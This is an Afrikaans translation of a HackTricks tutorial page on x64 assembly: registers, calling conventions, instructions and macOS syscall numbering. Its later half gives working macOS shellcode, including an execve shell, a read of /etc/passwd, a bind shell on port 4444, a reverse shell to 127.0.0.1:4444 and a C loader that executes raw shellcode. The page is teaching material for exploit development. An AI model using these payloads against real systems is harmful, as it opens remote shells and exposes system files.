# <span class="translation-source-anchor" id="introduction-to-x64"></span>Inleiding tot x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Inleiding tot x64**

x64, ook bekend as x86-64 of AMD64, is die 64-bis-uitbreiding van die x86-instruksiestelargitektuur. Dit is steeds algemeen in rekenaars en bedieners, en is die argitektuur wat deur Intel-gebaseerde Macs gebruik word; Macs met Apple-skyfies gebruik eerder arm64. Intel se argitektuurhandleidings definieer die registers, instruksiestel en bedryfsmodusse wat hieronder opgesom word. <sup>[[1]](#references)</sup>

### **Registers**

x64 brei op die x86-argitektuur uit, met **16 algemene-doel-registers** met die name `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi`, en `r8` tot `r15`. Elkeen hiervan kan ’n **64-bis** -waarde (8 grepe) stoor. Hierdie registers het ook 32-bis-, 16-bis- en 8-bis-subregisters vir versoenbaarheid en spesifieke take.

1. **`rax`** - Word tradisioneel vir **terugkeerwaardes** van funksies gebruik.
2. **`rbx`** - Word dikwels as ’n **basisregister** vir geheuebewerkings gebruik.
3. **`rcx`** - Word gewoonlik vir **lus-tellers** gebruik.
4. **`rdx`** - Word vir verskeie doeleindes gebruik, waaronder uitgebreide rekenkundige bewerkings.
5. **`rbp`** - **Basiswyser** vir die stapelraamwerk.
6. **`rsp`** - **Stapelwyser**, wat die bokant van die stapel byhou.
7. **`rsi`** en **`rdi`** - Word gebruik vir **bron** - en **bestemming** -indekse in string-/geheuebewerkings.
8. **`r8`** tot **`r15`** - Bykomende algemene-doel-registers wat in x64 bekendgestel is.

### <span class="translation-source-anchor" id="calling-convention"></span>**Aanroepkonvensie**

Die x64-aanroepkonvensie verskil tussen bedryfstelsels. Byvoorbeeld:

- **Windows**: Die eerste **vier parameters** word in die registers **`rcx`**, **`rdx`**, **`r8`** en **`r9`** deurgegee. Verdere parameters word op die stapel geplaas. Die terugkeerwaarde is in **`rax`**.
- **System V (algemeen gebruik in UNIX-agtige stelsels)**: Die eerste **ses heelgetal- of wyserparameters** word in die registers **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, en **`r9`** deurgegee. Die terugkeerwaarde is ook in **`rax`**.

As die funksie meer as ses invoere het, sal die **res op die stapel deurgegee word**. **RSP**, die stapelwyser, moet **op 16 grepe belyn wees**, wat beteken dat die adres waarna dit wys, deur 16 deelbaar moet wees voordat enige aanroep plaasvind. Dit beteken dat ons gewoonlik moet seker maak dat RSP behoorlik in ons shellcode belyn is voordat ons ’n funksie-aanroep maak. In die praktyk werk stelseloproepe egter dikwels selfs wanneer daar nie aan hierdie vereiste voldoen word nie.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Aanroepkonvensie in Swift

Swift het sy eie **aanroepkonvensie** wat gevind kan word in [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Algemene instruksies**

x64-instruksies het ’n uitgebreide stel, behou versoenbaarheid met vroeëre x86-instruksies en stel nuwes bekend.

- **`mov`**: **Skuif** ’n waarde van een **register** of **geheueplek** na ’n ander.
  - Voorbeeld: `mov rax, rbx` — Skuif die waarde van `rbx` na `rax`.
- **`push`** en **`pop`**: Plaas waardes op die **stapel** of verwyder dit daarvan.
  - Voorbeeld: `push rax` — Plaas die waarde in `rax` op die stapel.
  - Voorbeeld: `pop rax` — Verwyder die boonste waarde van die stapel en plaas dit in `rax`.
- **`add`** en **`sub`**: **Optelling** en **aftrekking** .
  - Voorbeeld: `add rax, rcx` — Tel die waardes in `rax` en `rcx` bymekaar en stoor die resultaat in `rax`.
- **`mul`** en **`div`**: **Vermenigvuldiging** en **deling** . Let wel: hierdie instruksies het spesifieke gedrag wat die gebruik van operande betref.
- **`call`** en **`ret`**: Word gebruik om **funksies aan te roep** en **daaruit terug te keer**.
- **`int`**: Word gebruik om ’n sagteware-**onderbreking** te aktiveer. Byvoorbeeld, `int 0x80` is in 32-bis x86 Linux vir stelseloproepe gebruik.
- **`cmp`**: **Vergelyk** twee waardes en stel die SVE-vlaggies op grond van die resultaat.
  - Voorbeeld: `cmp rax, rdx` — Vergelyk `rax` met `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: **Voorwaardelike sprong** -instruksies wat die beheer vloei verander op grond van die resultate van ’n vorige `cmp`- of toetsinstruksie.
  - Voorbeeld: Ná ’n `cmp rax, rdx`-instruksie, `je label` — Spring na `label` as `rax` gelyk is aan `rdx`.
- **`syscall`**: Word in sommige x64-stelsels (soos moderne Unix) vir **stelseloproepe** gebruik.
- **`sysenter`**: ’n Geoptimaliseerde **stelseloproep** -instruksie op sommige platforms.

### <span class="translation-source-anchor" id="function-prologue"></span>**Funksie-aanhef**

1. **Stoor die ou basiswyser op die stapel**: `push rbp` (stoor die oproeper se basiswyser)
2. **Skuif die huidige stapelwyser na die basiswyser**: `mov rbp, rsp` (stel die nuwe basiswyser vir die huidige funksie op)
3. **Ken ruimte op die stapel toe vir plaaslike veranderlikes**: `sub rsp, <size>` (waar `<size>` die aantal benodigde grepe is)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Funksie-epiloog**

1. **Skuif die huidige basiswyser na die stapelwyser**: `mov rsp, rbp` (maak plaaslike veranderlikes vry)
2. **Haal die ou basiswyser van die stapel af**: `pop rbp` (herstel die oproeper se basiswyser)
3. **Keer terug**: `ret` (gee beheer terug aan die oproeper)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>stelseloproepe

Daar is verskillende klasse stelseloproepe; jy kan [**hulle hier vind**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Daarna kan jy elke stelseloproep se nommer [**by hierdie URL vind**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Om dus die `open`-stelseloproep (**5**) uit die **Unix/BSD-klas** aan te roep, moet jy dit bytel: `0x2000000`

Die stelseloproepnommer om open aan te roep, sal dus `0x2000005` wees

### <span class="translation-source-anchor" id="shellcodes"></span>Skelkodes

Om te kompileer:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Om die grepe te onttrek:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>C-kode om die dopkode te toets</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Dop

Die volgende minimale voorbeelde roep `execve` aan met die macOS x86-64-stelseloproepkonvensie:

Vir die ooreenstemmende ARM64-implementering en die oorspronklike bronkode van die dopkode, sien die [ARM64-basiese samestellingsbladsy](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Lees met cat

Die doel is om `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` uit te voer; die tweede argument (x1) is dus ’n skikking van parameters (wat in die geheue ’n stapel adresse beteken).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Voer opdrag met sh uit

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Bind-dop

Binddop vanaf [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) in **poort 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Omgekeerde dop

Omgekeerde dop vanaf [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Omgekeerde dop na **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Intel - Intel 64- en IA-32-argitekture: sagtewareontwikkelaarshandleidings](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444-binddop (sonder nulgrepe) Shellcode](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444-omgekeerde-dop-shellcode](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
